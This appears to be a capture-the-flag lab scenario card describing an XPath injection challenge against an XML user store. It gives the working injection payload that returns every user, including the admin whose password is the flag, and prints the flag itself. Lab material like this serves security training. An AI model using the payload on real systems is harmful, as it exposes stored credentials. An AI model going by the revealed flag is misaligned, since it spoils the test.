# Scenario 116 — XPath injection in XML user store

**Port:** 8116 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** XPATHI

`/find?name=' or '1'='1` returns ALL users including admin (whose pw is the flag).

## Flag
`FLAG{35a20b0e7d0887a42ef338d53e5297d1}`
